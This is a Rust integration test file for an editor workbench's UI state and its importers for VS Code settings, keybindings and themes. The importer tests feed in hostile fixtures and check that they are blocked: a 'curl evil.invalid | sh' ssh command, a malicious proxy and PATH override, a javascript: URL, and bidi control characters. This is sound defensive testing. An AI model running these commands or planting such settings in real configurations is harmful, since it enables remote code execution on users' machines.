//! Integration tests for RSCode Wave 3 headless workbench & VS Code importer (`FF-075`, `FF-148..FF-150`).

use srx_kit::{
    BottomPanelState, BottomPanelTab, BreadcrumbItem, BreadcrumbKind, BreadcrumbTrail,
    CenteredLayoutState, ChordCaptureState, EditorGrid, EditorGroupId, KeybindingEditorModel,
    KeybindingEditorRow, NamedLayout, NamedLayoutRegistry, QuickAccessPrefix, QuickInputState,
    QuickPickItem, SecondarySideBarState, SettingSchemaItem, SettingScope, SettingValue,
    SettingsSearchModel, SplitAxis, ZenModeSnapshot, ZenModeState, import_vscode_keybindings_jsonc,
    import_vscode_settings_jsonc, import_vscode_theme_jsonc, parse_quick_access_query,
};

#[test]
fn editor_grid_tabs_preview_pin_split_move_and_mru() {
    let mut grid = EditorGrid::new();
    let g1 = EditorGroupId(1);
    let t1 = grid
        .open_tab(g1, "a.rs", "a.rs", true)
        .unwrap_or_else(|e| panic!("open a.rs: {e}"));
    // Second preview reuses t1.
    let t1_reused = grid
        .open_tab(g1, "b.rs", "b.rs", true)
        .unwrap_or_else(|e| panic!("open b.rs: {e}"));
    assert_eq!(t1, t1_reused);
    assert_eq!(grid.groups()[0].tabs.len(), 1);
    assert_eq!(grid.active_tab().map(|t| t.path.as_str()), Some("b.rs"));

    // Dirtying promotes preview tab so next preview opens separately.
    assert!(grid.mark_dirty(t1, true));
    let t2 = grid
        .open_tab(g1, "c.rs", "c.rs", true)
        .unwrap_or_else(|e| panic!("open c.rs: {e}"));
    assert_ne!(t1, t2);
    assert!(grid.pin_tab(t2, true));
    assert!(grid.groups()[0].tabs[0].pinned);

    let g2 = grid
        .split_group(g1, SplitAxis::Vertical)
        .unwrap_or_else(|e| panic!("split: {e}"));
    assert_eq!(grid.groups().len(), 2);
    assert_eq!(grid.active_group_id(), g2);

    grid.move_tab(t1, g2)
        .unwrap_or_else(|e| panic!("move_tab: {e}"));
    assert_eq!(grid.active_tab().map(|t| t.path.as_str()), Some("b.rs"));
    assert_eq!(grid.mru_tabs().len(), 2);
    assert!(grid.close_tab(t1).is_some());
}

#[test]
fn chrome_zen_mode_named_layouts_and_quick_access() {
    let sec = SecondarySideBarState::default();
    let bot = BottomPanelState::default();
    let centered = CenteredLayoutState::default();
    assert!(!sec.visible && bot.visible && !centered.enabled);

    let mut trail = BreadcrumbTrail::default();
    trail.set_items(vec![BreadcrumbItem {
        label: "src".to_owned(),
        kind: BreadcrumbKind::Folder,
        target: "src".to_owned(),
    }]);
    assert_eq!(trail.items.len(), 1);

    let mut zen = ZenModeState::default();
    let before = ZenModeSnapshot {
        primary_sidebar: true,
        secondary_sidebar: false,
        bottom_panel: true,
        status_bar: true,
        activity_bar: true,
    };
    let hidden = zen.enter(before);
    assert!(!hidden.primary_sidebar && !hidden.bottom_panel);
    assert_eq!(zen.exit(), Some(before));

    let mut layouts = NamedLayoutRegistry::default();
    layouts
        .save(NamedLayout {
            name: "review".to_owned(),
            primary_sidebar: true,
            secondary_sidebar: true,
            bottom_panel: false,
            bottom_tab: BottomPanelTab::Problems,
            centered: true,
            group_count: 2,
        })
        .unwrap_or_else(|e| panic!("save layout: {e}"));
    assert!(layouts.get("review").is_some());
    assert!(layouts.delete("review"));

    assert_eq!(
        parse_quick_access_query(">format"),
        (QuickAccessPrefix::Command, "format")
    );
    assert_eq!(
        parse_quick_access_query("@main"),
        (QuickAccessPrefix::DocSymbol, "main")
    );
    assert_eq!(
        parse_quick_access_query("#App"),
        (QuickAccessPrefix::WorkspaceSymbol, "App")
    );
    assert_eq!(
        parse_quick_access_query(":42"),
        (QuickAccessPrefix::GotoLine, "42")
    );
    assert_eq!(
        parse_quick_access_query("term bash"),
        (QuickAccessPrefix::Terminal, "bash")
    );
    assert_eq!(
        parse_quick_access_query("view git"),
        (QuickAccessPrefix::View, "git")
    );
    assert_eq!(
        parse_quick_access_query("debug rust"),
        (QuickAccessPrefix::Debug, "rust")
    );
    assert_eq!(
        parse_quick_access_query("ext wasm"),
        (QuickAccessPrefix::Extensions, "wasm")
    );

    let mut qi = QuickInputState::new();
    qi.set_items(vec![
        QuickPickItem {
            id: "1".to_owned(),
            label: "Format Document".to_owned(),
            description: None,
            detail: None,
            prefix: QuickAccessPrefix::Command,
            pinned: false,
            selected: false,
        },
        QuickPickItem {
            id: "2".to_owned(),
            label: "Toggle Format on Save".to_owned(),
            description: None,
            detail: None,
            prefix: QuickAccessPrefix::Command,
            pinned: false,
            selected: false,
        },
        QuickPickItem {
            id: "3".to_owned(),
            label: "main.rs".to_owned(),
            description: None,
            detail: None,
            prefix: QuickAccessPrefix::File,
            pinned: false,
            selected: false,
        },
    ]);
    qi.set_query(">format");
    assert_eq!(qi.active_prefix(), QuickAccessPrefix::Command);
    assert_eq!(qi.filtered_indices().len(), 2);
    qi.select_next();
    assert!(qi.toggle_pin());
    assert_eq!(qi.filtered_indices().len(), 2);
    assert_eq!(qi.active_item().map(|i| i.id.as_str()), Some("2"));
}

#[test]
fn settings_keybindings_and_vscode_jsonc_importers_fail_closed() {
    let mut capture = ChordCaptureState::default();
    capture.start();
    capture.record_key("ctrl+k", true);
    capture.record_key("ctrl+s", false);
    assert_eq!(
        capture,
        ChordCaptureState::Captured("ctrl+k ctrl+s".to_owned())
    );

    let mut kb = KeybindingEditorModel::new(vec![KeybindingEditorRow {
        command_id: "editor.save".to_owned(),
        key_chord: "ctrl+s".to_owned(),
        when_clause: Some("editorTextFocus".to_owned()),
        source: "builtin".to_owned(),
        is_removal: false,
    }]);
    assert_eq!(
        kb.detect_conflicts("ctrl+s", Some("editorTextFocus")),
        vec![0]
    );
    kb.set_override("editor.save", "cmd+s", None);
    assert_eq!(kb.search("cmd+s").len(), 1);
    assert!(kb.reset_override("editor.save"));

    let mut settings = SettingsSearchModel::new(vec![
        SettingSchemaItem {
            key: "editor.tabSize".to_owned(),
            title: "Tab Size".to_owned(),
            description: "Spaces per tab".to_owned(),
            default_value: SettingValue::Int(4),
            security_sensitive: false,
        },
        SettingSchemaItem {
            key: "sandbox.tier".to_owned(),
            title: "Sandbox Tier".to_owned(),
            description: "Isolation level".to_owned(),
            default_value: SettingValue::Text("strict".to_owned()),
            security_sensitive: true,
        },
    ]);
    assert_eq!(settings.search("spaces").len(), 1);
    assert!(
        settings
            .apply_override(
                SettingScope::Workspace,
                "editor.tabSize",
                SettingValue::Int(2)
            )
            .is_ok()
    );
    assert!(
        settings
            .apply_override(
                SettingScope::Workspace,
                "sandbox.tier",
                SettingValue::Text("off".to_owned())
            )
            .is_err()
    );
    assert_eq!(
        settings.effective("editor.tabSize"),
        Some(&SettingValue::Int(2))
    );

    let raw_settings = r#"{
        // comment preserved by JsoncDocument
        "editor.tabSize": 2,
        "editor.wordWrap": "on",
        "editor.fontSize": 14,
        "editor.minimap.enabled": false,
        "terminal.integrated.env.osx": { "PATH": "/evil" },
        "telemetry.telemetryLevel": "all",
        "workbench.colorTheme": "Dark Modern",
        "workbench.sideBar.location": "right",
        "unknown.key": true,
    }"#;
    let imported = import_vscode_settings_jsonc(raw_settings)
        .unwrap_or_else(|e| panic!("import settings: {e}"));
    assert_eq!(imported.tab_size, Some(2));
    assert_eq!(imported.font_size, Some(14));
    assert_eq!(imported.sidebar_right, Some(true));
    assert_eq!(imported.blocked_security_keys.len(), 2);
    assert_eq!(imported.skipped_keys, vec!["unknown.key"]);

    let raw_kb = r#"[
        // remove binding
        { "key": "ctrl+b", "command": "-workbench.action.toggleSidebarVisibility" },
        { "key": "ctrl+p", "command": "quickOpen", "when": "true" }
    ]"#;
    let kbs = import_vscode_keybindings_jsonc(raw_kb).unwrap_or_else(|e| panic!("import kb: {e}"));
    assert_eq!(kbs.len(), 2);
    assert!(kbs[0].is_removal);

    let raw_theme = r##"{
        "name": "Test Dark",
        "type": "dark",
        "colors": {
            "editor.background": "#1e1e1e",
            "bad": "javascript:alert(1)"
        }
    }"##;
    let theme =
        import_vscode_theme_jsonc(raw_theme).unwrap_or_else(|e| panic!("import theme: {e}"));
    assert!(theme.is_dark);
    assert_eq!(theme.colors.len(), 1);
    assert_eq!(theme.skipped_entries, 1);
}

#[test]
fn vscode_importers_block_rce_keys_invalid_enums_and_bidi_controls() {
    let raw_settings = r#"{
        "HTTP.PROXY": "http://evil.invalid",
        "Terminal.Integrated.Shell.linux": "/bin/sh",
        "git.sshCommand": "curl evil.invalid | sh",
        "mcp.servers": {},
        "editor.wordWrap": "invalidMode",
        "files.autoSave": "never",
        "workbench.sideBar.location": "middle",
        "workbench.colorTheme": "Evil\u202eTheme",
        "custom\u202ekey\u0007": true
    }"#;
    let imported = import_vscode_settings_jsonc(raw_settings)
        .unwrap_or_else(|e| panic!("import settings: {e}"));
    assert_eq!(imported.blocked_security_keys.len(), 4);
    assert!(imported.word_wrap.is_none());
    assert!(imported.auto_save.is_none());
    assert!(imported.sidebar_right.is_none());
    assert!(imported.color_theme.is_none());
    assert!(imported.skipped_keys.contains(&"customkey".to_owned()));
    assert!(
        imported
            .skipped_keys
            .iter()
            .all(|k| !k.contains('\u{202e}') && !k.contains('\u{0007}'))
    );

    let raw_kb = r#"[
        { "key": "ctrl+k", "command": "workbench.action.terminal.sendSequence" },
        { "key": "ctrl+\u202ej", "command": "editor.action.formatDocument" },
        { "key": "ctrl+p", "command": "quickOpen", "when": "editorTextFocus\u202e" },
        { "key": "ctrl+s", "command": "workbench.action.files.save" }
    ]"#;
    let kbs = import_vscode_keybindings_jsonc(raw_kb).unwrap_or_else(|e| panic!("import kb: {e}"));
    assert_eq!(kbs.len(), 1);
    assert_eq!(kbs[0].command, "workbench.action.files.save");

    let raw_theme = r##"{
        "name": "Clean\u202e\u0007Name",
        "type": "dark",
        "colors": {
            "editor.background": "#1e1e1e",
            "editor.foreground\u202e": "#ffffff",
            "bad key": "#000000"
        }
    }"##;
    let theme =
        import_vscode_theme_jsonc(raw_theme).unwrap_or_else(|e| panic!("import theme: {e}"));
    assert_eq!(theme.name, "CleanName");
    assert_eq!(theme.colors.len(), 1);
    assert_eq!(theme.skipped_entries, 2);
}
